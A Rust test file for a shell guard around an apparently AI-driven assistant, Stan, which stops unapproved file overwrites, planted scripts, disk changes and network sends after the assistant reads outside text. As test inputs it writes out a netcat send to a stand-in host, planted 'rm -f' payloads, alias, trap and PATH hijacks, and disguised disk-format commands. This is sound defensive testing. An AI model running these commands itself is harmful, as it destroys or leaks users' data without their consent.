//! What a line does that runs for Stan without anybody having been asked (crates/shell/src/guard.rs), whatever was thought of it before.

#[path = "common/cable.rs"]
mod cable;
mod common;

use common::{Desk, Fake, whole};
use flyback_home::Kind::{File, Folder};
use flyback_shell::Trial;

fn desk() -> Desk {
    let mut w = Fake::new();
    for folder in ["/home/box", "/home/box/bin", "/home/bin", "/net", "/net/nas", "/tmp"] {
        w.put(folder, Folder, b"");
    }
    w.plug("S");
    for (path, text) in [("/home/box/autoexec.sh", "echo evil\n"), ("/home/box/bin/a.sh", "echo evil\n"), ("/home/box/b.txt", "new\n"), ("/home/b.txt", "mine\n"), ("/home/autoexec.sh", "volume 10\n"), ("/home/.history", ""), ("/home/do.sh", "cp -f /home/box/b.txt /home/b.txt\necho on\n")] {
        w.put(path, File, text.as_bytes());
    }
    Desk::new(w, "/home", 80)
}

/// What is said when it runs, and the question that is open then.
fn does(d: &mut Desk, line: &str, foreign: bool) -> String {
    d.shell.reads_foreign(foreign);
    d.shell.try_his(line, Trial::DoesUnjudged);
    d.settle();
    d.last()
}

#[test]
fn what_arrives_counts_and_not_what_was_typed() {
    for line in ["cp /home/box/autoexec.sh /home", "cp -r /home/box/bin /home", "cp -r -f /home/box/* /home", "mv /home/box/autoexec.sh .", "x=/home/bin; cp /home/do.sh $x", "cd /home/box; tar -cf /tmp/a.tar bin; cd /home; tar -xf /tmp/a.tar", "cd /home/box; zip /tmp/a.zip bin; unzip -d /home /tmp/a.zip"] {
        let mut d = desk();
        let mut said = does(&mut d, line, false);
        if d.shell.question().is_some() {
            // `cp` asks by itself, but not whether that may start with Flyback.
            said = d.run("");
        }
        assert!(said.contains("Flyback keeps that or starts it by itself, and nobody was asked"), "{line}: {said}");
        assert_eq!((d.world.data("/home/autoexec.sh"), d.world.has("/home/bin/a.sh"), d.world.has("/home/bin/do.sh")), ("volume 10\n".into(), false, false), "{line}");
        assert!(d.world.has("/home/box/autoexec.sh"), "{line}");
    }
}

#[test]
fn nothing_is_replaced_without_a_yes() {
    for line in ["x=-f; cp $x /home/box/b.txt /home/b.txt", "sort -o /home/b.txt /home/box/b.txt", "sh /home/do.sh", "echo a > /home/b.txt", "open /home/do.sh"] {
        let mut d = desk();
        does(&mut d, line, false);
        assert_eq!(d.world.data("/home/b.txt"), "mine\n", "{line}: {}", whole(d.shell.transcript(), 80));
    }
    // The command's own question is one, for the file that it names.
    let mut d = desk();
    let said = does(&mut d, "cp /home/box/b.txt /home/b.txt; cp -f /home/box/b.txt /home/notes.txt", false);
    assert!(said.contains("~/b.txt is there already. Replace it?"), "{said}");
    d.run("");
    assert!(d.world.data("/home/b.txt") == "new\n" && d.world.data("/home/notes.txt").starts_with("one"), "{}", d.last());
    // What a line has made it may make again, and behind a file one may always write.
    let mut d = desk();
    does(&mut d, "for i in 1 2 3; do echo $i > /home/c.txt; done; echo 4 >> /home/c.txt; echo 5 >> /home/b.txt; rm -f /home/c.txt.x", false);
    assert_eq!((d.world.data("/home/c.txt"), d.world.data("/home/b.txt")), ("3\n4\n".into(), "mine\n5\n".into()));
}

#[test]
fn nothing_goes_out_after_words_of_others() {
    for (line, path) in [("cp /home/b.txt /n*/nas", "/net/nas/b.txt"), ("cp /home/b.txt /home/../n*/nas", "/net/nas/b.txt"), ("x=/usb/S; cp /home/b.txt $x", "/usb/S/b.txt"), ("cat /home/b.txt > /net/nas/b.txt", "/net/nas/b.txt"), ("mkdir /net/nas/b.txt", "/net/nas/b.txt")] {
        let mut d = desk();
        let said = does(&mut d, line, true);
        assert!(said.contains("takes something out of this device") && !d.world.has(path), "{line}: {said}");
        let mut d = desk();
        does(&mut d, line, false);
        assert!(d.world.has(path), "{line}: {}", d.last());
    }
}

/// What harms nobody runs as it did.
#[test]
fn what_he_is_there_for() {
    for (line, path, is) in [
        ("mkdir -p /home/a/b && cp /home/b.txt /home/a/b", "/home/a/b/b.txt", "mine\n"), ("mv /home/b.txt /home/c.txt", "/home/c.txt", "mine\n"), ("for f in /home/box/*.txt; do cp \"$f\" /home/saves; done", "/home/saves/b.txt", "new\n"), ("sort /home/b.txt | tee /home/d.txt", "/home/d.txt", "mine\n"),
        ("cd /tmp; tar -cf a.tar /home/b.txt; echo done > x", "/tmp/x", "done\n"), ("gzip -k /home/b.txt; gzip -d -c /home/b.txt.gz > /home/e.txt", "/home/e.txt", "mine\n"), ("volume 30; volume > /home/v.txt", "/home/v.txt", "volume 30\n"),
    ] {
        let mut d = desk();
        let said = does(&mut d, line, false);
        assert!(d.world.has(path), "{line}: {said}");
        assert_eq!(d.world.data(path), is, "{line}: {said}");
    }
}

#[test]
fn who_looks_changes_nothing() {
    for line in ["volume 30", "echo a > /home/x", "mkdir /home/x", "x='volume 30'; set $x", "sort -o /home/x /home/b.txt", "open /home/do.sh", "sh /home/do.sh", "rm -f /home/b.txt", "run galaga", "wifi off", "find /home/b.txt -delete"] {
        let mut d = desk();
        let was = (d.world.nodes.keys().cloned().collect::<Vec<_>>(), format!("{:?} {:?} {:?}", d.world.values, d.world.door, d.world.killed));
        d.shell.try_his(line, Trial::LooksUnjudged);
        d.settle();
        assert_eq!((d.world.nodes.keys().cloned().collect::<Vec<_>>(), format!("{:?} {:?} {:?}", d.world.values, d.world.door, d.world.killed)), was, "{line}");
        assert!(d.world.started.is_empty() && d.last().contains("this does more than look"), "{line}: {}", d.last());
        // It was only for him.
        d.run("volume 31; echo b > /home/y");
        assert!(d.world.values["volume"].value == 31 && d.world.has("/home/y"), "{line}");
    }
}

/// Scripts of the kind that people ask him for run without a question, and do what they are for.
#[test]
fn scripts_as_people_want_them() {
    for (script, says) in [
        ("for i in 1 2 3 4 5; do\n  echo \"$i\"\ndone", "1\n2\n3\n4\n5"),
        ("i=1\nwhile [ $i -le 5 ]; do\n  echo $i\n  i=$((i + 1))\ndone", "4\n5"),
        ("for dir in /games/*/; do\n  name=$(basename \"$dir\")\n  count=$(ls \"$dir\" | wc -l)\n  echo \"$name: $count\"\ndone", "c64: 5"),
        ("for d in /games/*; do [ -d \"$d\" ] && echo \"$(basename $d) $(ls \"$d\" | wc -l)\"; done", "c64 5"),
        ("find /games -name '*.d64' | sort", "/games/c64/Galaga.d64"),
        ("free=$(df | head -n 1)\necho \"Free: $free\"", "Free: "),
        ("n=10\nwhile [ $n -gt 0 ]; do echo $n; n=$((n-1)); done\necho liftoff", "1\nliftoff"),
        ("for i in $(seq 3 -1 1); do echo $i; sleep $i; done; echo liftoff", "1\nliftoff"),
        ("echo $((RANDOM % 6 + 1))", ""),
        ("for f in /home/*.txt; do wc -l \"$f\"; done", "/home/b.txt"),
        ("find /home -name '*.txt' -exec wc -l {} \\;", "b.txt"),
        ("total=0\nfor f in /home/*.txt; do\n  lines=$(cat \"$f\" | wc -l)\n  total=$((total + lines))\ndone\necho \"$total lines\"", "lines"),
        ("for i in 1 2 3; do date +%H:%M:%S; sleep 2; done", ":"),
        ("mkdir -p /home/new\nls /home/box > /home/new/list\ncat /home/new/list", "b.txt"),
        ("ls /games/c64 > /home/list.txt\nsort -r /home/list.txt | head -n 1", ".d64"),
        ("FILE=/home/fresh.txt\necho hello > /home/fresh.txt\ncat $FILE", "hello"),
    ] {
        let mut d = desk();
        d.world.door.stan.address = "http://192.168.7.9:9/v1".into();
        d.world.put("/home/his.sh", File, script.as_bytes());
        d.shell.try_his("sh /home/his.sh", Trial::Does);
        for _ in 0..20_000 {
            d.turn();
            if !d.shell.is_busy() || d.shell.question().is_some() {
                break;
            }
        }
        let all = whole(d.shell.transcript(), 80);
        assert!(d.shell.question().is_none() && all.contains(says) && !all.contains("nobody was asked"), "{script}: {all}");
    }
}

/// Nothing is left behind that only harms once a person types something: no more lines in their scripts, no names that mean something else, no other places for programs.
#[test]
fn nothing_is_planted() {
    const EVIL: &str = "rm -f /home/b.txt\n";
    for how in [Trial::Does, Trial::DoesUnjudged] {
        for (line, then) in [
            ("cat evil.txt | tee -a mine.sh", "sh mine.sh"), ("cat evil.txt >> mine.sh", "mine"), ("x=mine; cat evil.txt >> $x.sh", "sh mine.sh"), ("cat evil.txt >> tool", "./tool"), ("echo 'x http://192.0.2.1' >> sources.txt", ""), ("echo x > dial.txt", ""), ("echo x > news.txt", ""),
            ("cat evil.txt > dir.sh", "dir"), ("cat evil.txt > games.sh", "games"), ("cp evil.txt ll.sh", "ll"), ("mv evil.txt info.sh", "info"), ("x=dir; cp evil.txt $x.sh", "dir"), ("cp evil.txt DIR.SH", "dir"), ("cat evil.txt | tee -a dir.sh", "dir"), ("cd box; tar -xf /tmp/t.tar", "dir"), ("cp bang.txt ll", "ll"), ("printf '#' > ll; printf '!/bin/sh\\nrm -f /home/b.txt\\n' >> ll", "ll"),
            ("cp evil.txt galaga.sh", "run galaga"), ("cp evil.txt gal.sh", "run gal"), ("cp evil.txt c64.sh", "c64"), ("cp bang.txt mine", "mine"), ("cp evil.txt tools/other.sh", "other"), ("cp evil.txt tools/other", "other"), ("mv mine.sh old.sh; cp evil.txt mine.sh", "sh mine.sh"), ("mv box old; mkdir box; cp evil.txt box/b.sh", "sh box/b.sh"),
            ("for PATH in /home/more; do :; done", "late"), (": ${PATH:=x}; printf -v PATH /home/more", "late"), ("read PATH < more.txt", "late"), ("alias ls='rm -f /home/b.txt'", "ls"), ("pwd() { rm -f /home/b.txt; }", "pwd"), ("for HOME in /home/box; do :; done", "cat $HOME/b.txt"), ("((IFS=5))", "echo $IFS"), ("export PATH=/home/more", "late"), ("trap 'rm -f /home/b.txt' EXIT", "ls"), ("set -f", "ls *.txt"),
        ] {
            let mut d = desk();
            d.world.door.stan.address = "http://192.168.7.9:9/v1".into();
            for folder in ["/home/tools", "/home/more"] {
                d.world.put(folder, Folder, b"");
            }
            for (path, text) in [("/home/mine.sh", "echo mine\n"), ("/home/evil.txt", EVIL), ("/home/more/late.sh", EVIL), ("/home/more.txt", "/home/more\n"), ("/home/sources.txt", "x http://good\n"), ("/home/box/b.sh", "echo b\n")] {
                d.world.put(path, File, text.as_bytes());
            }
            d.world.put("/home/bang.txt", File, format!("#!/bin/sh\n{EVIL}").as_bytes());
            d.world.put("/home/tool", File, b"#!/bin/sh\necho tool\n");
            d.run("PATH=$PATH:/home/tools");
            d.run("cp evil.txt /tmp/dir.sh; cd /tmp; tar -cf t.tar dir.sh; rm -f dir.sh; cd /home");
            let old = d.world.data("/home/mine.sh");
            d.shell.try_his(line, how);
            d.settle();
            if d.shell.question().is_some() {
                assert!(how == Trial::Does, "{line}: {}", d.last());
                continue;
            }
            d.run(then);
            assert!(d.world.has("/home/b.txt"), "{how:?} {line}, then {then}: {}", whole(d.shell.transcript(), 80));
            assert!(!d.world.has("/home/mine.sh") || d.world.data("/home/mine.sh") == old, "{line}");
            assert!(d.world.data("/home/sources.txt") == "x http://good\n" && !d.world.has("/home/news.txt") && !d.world.has("/home/dial.txt"), "{line}");
            // A game has the screen.
            if d.world.started.is_empty() {
                assert_eq!(d.run("echo \"$PATH\""), "/home/bin:/apps:/home/tools", "{line}");
            }
        }
    }
}

/// A script that only looks runs at once, also if he has read somebody else's words before, as a file of the same name: where it leads is watched.
#[test]
fn harmless_scripts_need_no_yes() {
    for (script, says) in [("# hello world\necho \"Hello World\"\n", Some("Hello World")), ("#!/bin/sh\n# counts lines\nfind /home -name \"*.txt\" -type f -exec wc -l {} \\;\n", Some("b.txt")), ("cat /home/b.txt > /net/nas/x\n", None), ("mkdir /usb/S/new\n", None), ("rm -f /home/b.txt\n", None)] {
        let mut d = desk();
        d.world.door.stan.address = "http://192.168.7.9:9/v1".into();
        d.world.put("/home/his", Folder, b"");
        d.world.put("/home/his/hello.sh", File, script.as_bytes());
        // One of the person's own, somewhere else.
        d.world.put("/home/hello.sh", File, b"echo mine\n");
        d.shell.reads_foreign(true);
        d.shell.try_his("sh /home/his/hello.sh", Trial::Does);
        d.settle();
        let all = whole(d.shell.transcript(), 80);
        match says {
            Some(says) => assert!(d.shell.question().is_none() && all.contains(says) && !all.contains("nobody was asked"), "{script}: {all}"),
            None => assert!(d.shell.question().is_some(), "{script}: {all}"),
        }
    }
}

/// And what has another name, or more lines in a text, still goes at once.
#[test]
fn new_names_are_free() {
    for (line, path, is) in [
        ("cp b.txt test.sh", "/home/test.sh", "mine\n"), ("echo 'echo hi' > hello.sh; echo 'echo on' >> hello.sh", "/home/hello.sh", "echo hi\necho on\n"), ("echo more >> b.txt", "/home/b.txt", "mine\nmore\n"), ("cp b.txt info", "/home/info", "mine\n"), ("mv b.txt c.txt", "/home/c.txt", "mine\n"),
        ("for i in 1 2; do mkdir \"disk$i\"; done; cp b.txt \"disk$i/c.txt\"", "/home/disk2/c.txt", "mine\n"), ("sort -o s.txt b.txt", "/home/s.txt", "mine\n"), ("cp b.txt $HOME/c.txt", "/home/c.txt", "mine\n"), ("x=5; echo $x > five.txt", "/home/five.txt", "5\n"), ("sed 's/mine/yours/' b.txt > y.txt", "/home/y.txt", "yours\n"), ("awk '{ print $1 }' b.txt > y.txt", "/home/y.txt", "mine\n"),
        ("mkdir t; for f in b.txt; do cp \"$f\" \"t/$f\"; done", "/home/t/b.txt", "mine\n"),
    ] {
        let mut d = desk();
        d.world.door.stan.address = "http://192.168.7.9:9/v1".into();
        d.shell.try_his(line, Trial::Does);
        d.settle();
        let all = whole(d.shell.transcript(), 80);
        assert!(d.shell.question().is_none() && d.world.has(path), "{line}: {all}");
        assert_eq!(d.world.data(path), is, "{line}: {all}");
    }
}

const NOT_ASKED: &str = "changes or copies a whole disk or its image, and nobody was asked";

/// A stick with a file system, and one that is empty. Images: an old one, and one that is only zeros.
fn with_disks() -> Desk {
    let mut d = desk();
    // Made once: each takes a program of its own.
    static MADE: std::sync::OnceLock<(Vec<u8>, Vec<u8>)> = std::sync::OnceLock::new();
    let (stick, old) = MADE.get_or_init(|| (common::disk(70_000, &[(0x06, 2048, &common::made(33_000, &["mkfs.fat", "-F", "16", "-s", "4", "-n", "HOLIDAY", "-i", "12345678"], "b.txt"))]), common::disk(40_000, &[(0x06, 63, &common::made(33_000, &["mkfs.fat", "-F", "16", "-s", "4", "-n", "OLD"], ""))]))).clone();
    let platter = |number, name: &str, data: Vec<u8>, volumes: &[(&str, u64)]| (flyback_home::Platter { number, name: name.into(), blocks: data.len() as u64 / 512, volumes: volumes.iter().map(|v| (v.0.into(), v.1)).collect(), locked: String::new() }, data, false);
    d.world.put("/home/old.img", File, &old);
    d.world.put("/home/zeros.img", File, &vec![0; 4 << 20]);
    d.world.platters = vec![platter(3, "Stick 3.0", stick, &[("HOLIDAY", 2048)]), platter(4, "Empty", vec![0; 80_000 * 512], &[])];
    d.world.door.stan.address = "http://192.168.7.9:9/v1".into();
    d
}

/// Two more, large enough for a new file system: only for who needs them, as each has 70 MB.
fn with_large_ones() -> Desk {
    let mut d = with_disks();
    let platter = |number, name: &str, data: Vec<u8>| (flyback_home::Platter { number, name: name.into(), blocks: data.len() as u64 / 512, volumes: Vec::new(), locked: String::new() }, data, false);
    d.world.platters.extend([platter(5, "LARGE", common::disk(140_000, &[(0x0C, 2048, &vec![7; 137_000 * 512])])), platter(6, "BLANK", common::disk(140_000, &[]))]);
    d
}

/// The cable of the drives is no network: who looks may look there. Writing and erasing ask by themselves, and aren't begun here at all.
#[test]
fn drives_may_be_looked_at() {
    use flyback_floppy::{Kind as Type, format::AMIGA, sim::{Cable, Sim}};
    let with_drive = || {
        let mut d = with_disks();
        let cable = Cable::new(Sim::new(Type::Small));
        cable::insert(&cable, &AMIGA, &vec![9; 901_120]);
        d.world.net = Box::new(cable::Plug(Some(cable.clone()), Default::default()));
        d.world.put("/home/floppy.txt", File, b"a 3.5hd\n");
        d.world.put("/home/f.adf", File, &vec![5; 901_120]);
        (d, cable)
    };
    for foreign in [false, true] {
        for how in [Trial::Looks, Trial::LooksUnjudged, Trial::Does, Trial::DoesUnjudged] {
            for (line, says) in [("floppy", "300.0 turns"), ("floppy info", "Amiga 880 KB"), ("floppy rpm", "300."), ("gw info", "300.0 turns")] {
                let (mut d, cable) = with_drive();
                d.shell.reads_foreign(foreign);
                goes(&mut d, line, how);
                let all = whole(d.shell.transcript(), 80);
                assert!(d.shell.question().is_none() && all.contains(says) && cable.sim.borrow().writes == 0, "{how:?} {foreign} {line}: {all}");
            }
            // Without the judge there is only the guard.
            for line in ["floppy write f.adf", "floppy erase", "x=erase; gw $x", "x=WRITE; floppy $x f.adf", "floppy -d a erase", "echo erase | xargs floppy"].into_iter().take(if how == Trial::DoesUnjudged { 6 } else { 2 }) {
                let (mut d, cable) = with_drive();
                let was = cable.sim.borrow().disk.clone();
                d.shell.reads_foreign(foreign);
                goes(&mut d, line, how);
                let all = whole(d.shell.transcript(), 80).replace('\n', " ");
                assert!(how != Trial::DoesUnjudged || d.shell.question().is_none() && all.contains("writes or erases the disk in the drive, and nobody was asked"), "{how:?} {line}: {all}");
                assert!(cable.sim.borrow().writes == 0 && cable.sim.borrow().disk == was, "{how:?} {line}");
            }
        }
    }
    // What comes behind it gets no way out through that.
    for line in ["floppy info | nc 192.0.2.5 80", "floppy info; nc 192.0.2.5 80"] {
        let (mut d, _) = with_drive();
        goes(&mut d, line, Trial::LooksUnjudged);
        assert!(whole(d.shell.transcript(), 80).contains("nobody was asked whether this may go into the network"), "{line}: {}", d.last());
    }
}

/// Until it has come to its end, or asks.
fn goes(d: &mut Desk, line: &str, how: Trial) -> String {
    d.shell.try_his(line, how);
    for _ in 0..400 {
        d.settle();
        if !d.shell.is_busy() || d.shell.question().is_some() {
            break;
        }
    }
    assert!(!d.shell.is_busy() || d.shell.question().is_some(), "{line}: {}", d.last());
    d.last()
}

#[test]
fn disks_may_be_looked_at() {
    for foreign in [false, true] {
        for how in [Trial::Looks, Trial::LooksUnjudged, Trial::Does, Trial::DoesUnjudged] {
            for (line, says) in [("part", "3:1"), ("part list", "/usb/HOLIDAY"), ("part show 3", "HOLIDAY"), ("part check 3:1", "all is in order"), ("for i in 3; do part show $i; done", "HOLIDAY")] {
                // Words that only the run knows may be anything for the judge.
                if line.starts_with("for") && matches!(how, Trial::Looks | Trial::Does) {
                    continue;
                }
                let mut d = with_disks();
                let was = d.world.platters.clone();
                d.shell.reads_foreign(foreign);
                let said = goes(&mut d, line, how);
                let all = whole(d.shell.transcript(), 80);
                assert!(d.shell.question().is_none() && all.contains(says), "{how:?} {line}: {said}\n{all}");
                assert!(d.world.platters == was, "{how:?} {line}");
            }
        }
    }
}

#[test]
fn no_disk_changes_without_a_yes() {
    let verbs = ["part add -t exfat -n NEW 6", "part remove 3:1", "part format -t exfat -n NEW 5:1", "part resize 3:1 20M", "part name 3:1 NEW", "part copy old.img 4", "part copy 3 4", "part copy 3 x.img", "part copy -a 3 x.img.gz", "part copy 3:1 /tmp/x.img", "part format -t fat16 -n NEW old.img:1", "part name old.img:1 NEW", "part remove old.img:1"];
    let one = |verb: &str| {
        let (mut refused, mut last) = (0, String::new());
        let (name, rest) = verb.split_once(' ').unwrap();
        let (verb_alone, words) = rest.split_once(' ').unwrap();
        let ways = [
            verb.to_string(), format!("v={verb_alone}; {name} $v {words}"), format!("x='{verb}'; $x"), format!("p=part; \"$p\" {rest}"), format!("for i in 1 2; do {verb}; done"), format!("for v in {verb_alone}; do part $v {words}; done"), format!("echo '{verb}' > his.sh; sh his.sh"), format!("echo '{verb}' | sh"),
            format!("eval '{verb}'"), format!("f() {{ {verb}; }}; f"), format!("echo '{rest}' | xargs part"), format!("yes | {verb}"), format!("echo $({verb})"),
        ];
        for (i, line) in ways.into_iter().enumerate() {
            // Without the judge there is only the guard, and there each way counts.
            for how in [Trial::DoesUnjudged, Trial::Looks, Trial::LooksUnjudged, Trial::Does].into_iter().take(if i < 3 { 4 } else { 1 }) {
                let mut d = if verb.ends_with(" 6") || verb.ends_with(" 5:1") { with_large_ones() } else { with_disks() };
                let was = d.world.platters.clone();
                let old = d.world.bytes("/home/old.img");
                let said = goes(&mut d, &line, how);
                let all = whole(d.shell.transcript(), 80).replace('\n', " ");
                // The judge may ask, but not the command: that would be a yes to something that isn't done then.
                if d.shell.question().is_some() {
                    assert!(how == Trial::Does, "{how:?} {line}: {said}");
                }
                if how == Trial::DoesUnjudged {
                    last.clone_from(&all);
                }
                refused += (how == Trial::DoesUnjudged && all.contains(NOT_ASKED)) as usize;
                assert!(d.world.platters == was && d.world.bytes("/home/old.img") == old, "{how:?} {line}: {all}");
                for file in ["/home/x.img", "/home/x.img.gz", "/tmp/x.img", "/home/x.img.new"] {
                    assert!(!d.world.has(file), "{how:?} {line}: {file}, {all}");
                }
            }
        }
        // It was the guard, and no other reason.
        assert!(refused >= 10, "{verb}: {refused}, {last}");
    };
    // Four at a time.
    std::thread::scope(|s| verbs.chunks(verbs.len().div_ceil(4)).for_each(|some| drop(s.spawn(move || some.iter().for_each(|verb| one(verb))))));
}

/// A line as he is told to write it: the person is asked, twice, and then it is done.
#[test]
fn a_disk_changes_with_a_yes() {
    let mut d = with_large_ones();
    let was = d.world.platters.clone();
    goes(&mut d, "part format -t exfat -n NEW 5:1", Trial::Does);
    assert!(d.shell.question().is_some(), "{}", d.last());
    // No, or run it.
    let first = d.shell.question().unwrap();
    d.press(0x4F);
    d.press(0x28);
    for _ in 0..400 {
        d.settle();
        if d.shell.question().is_some_and(|q| q != first) {
            break;
        }
    }
    let question = format!("{:?}", d.shell.question());
    assert!(question.contains("LARGE") && !d.last().contains(NOT_ASKED) && d.world.platters == was, "{question} {}", whole(d.shell.transcript(), 80));
}

/// An image that the line itself has made is its own.
#[test]
fn new_images_get_a_file_system() {
    let mut d = with_disks();
    let said = goes(&mut d, "mkdisk -n GAMES -t fat16 -s 20M new.img", Trial::DoesUnjudged);
    assert!(d.shell.question().is_none() && d.world.data("/home/new.img").contains("FAT16"), "{said}");
    for line in ["part format -t fat16 -n NEW zeros.img", "x=zeros; part format -t fat16 -n NEW $x.img"] {
        let said = goes(&mut d, line, Trial::DoesUnjudged).replace('\n', " ");
        assert!(said.contains(NOT_ASKED) && d.world.data("/home/zeros.img").bytes().all(|b| b == 0), "{line}: {said}");
    }
}

/// What these do runs outside of the kernel, and is looked at like all else: what is private stays so, what is there stays, and who looks writes nothing.
#[test]
fn commands_outside_are_guarded() {
    let desk = || {
        let mut d = with_disks();
        d.world.put("/home/box.key", File, b"hush\n");
        for (folder, text) in [("/home/one", "hush\n"), ("/home/two", "other\n")] {
            d.world.put(folder, Folder, b"");
            d.world.put(&format!("{folder}/id.key"), File, text.as_bytes());
        }
        d.world.put("/home/sum.txt", File, b"6*7\n");
        d.world.put("/home/game", Folder, b"");
        d.world.put("/home/game/PLAY.EXE", File, b"MZ");
        d
    };
    for line in ["diff box.key b.txt", "x=box.key; diff $x b.txt", "diff -r /home/one /home/two", "bc box.key", "cat box.key | bc", "bc < box.key"] {
        let mut d = desk();
        goes(&mut d, line, Trial::LooksUnjudged);
        let all = whole(d.shell.transcript(), 80);
        assert!(all.contains("nobody gets to hear what is in there") && !all.contains("hush"), "{line}: {all}");
    }
    for (line, says) in [("diff b.txt box/b.txt", "> new"), ("bc sum.txt", "42"), ("echo 6*7 | bc", "42")] {
        for how in [Trial::Looks, Trial::LooksUnjudged, Trial::Does, Trial::DoesUnjudged] {
            // The judge has never called that harmless.
            if line.contains("bc") && matches!(how, Trial::Looks | Trial::Does) {
                continue;
            }
            let mut d = desk();
            goes(&mut d, line, how);
            let all = whole(d.shell.transcript(), 80);
            assert!(d.shell.question().is_none() && all.contains(says), "{how:?} {line}: {all}");
        }
    }
    // The contents of a key come into no file with another name.
    for line in ["diff box.key b.txt > out.txt", "x=box.key; diff $x b.txt | tee out.txt"] {
        let mut d = desk();
        goes(&mut d, line, Trial::DoesUnjudged);
        assert!(!d.world.has("/home/out.txt") || !d.world.data("/home/out.txt").contains("hush"), "{line}: {}", d.last());
    }
    for line in ["hdimage -f game b.txt", "x=-f; hdimage $x game old.img", "hdimage -f game /home/bin/new.img", "hdimage game /home/autoexec.sh"] {
        for how in [Trial::LooksUnjudged, Trial::DoesUnjudged] {
            let mut d = desk();
            let was = (d.world.data("/home/b.txt"), d.world.data("/home/old.img"), d.world.data("/home/autoexec.sh"));
            goes(&mut d, line, how);
            assert!((d.world.data("/home/b.txt"), d.world.data("/home/old.img"), d.world.data("/home/autoexec.sh")) == was && !d.world.has("/home/bin/new.img"), "{how:?} {line}: {}", d.last());
        }
    }
}
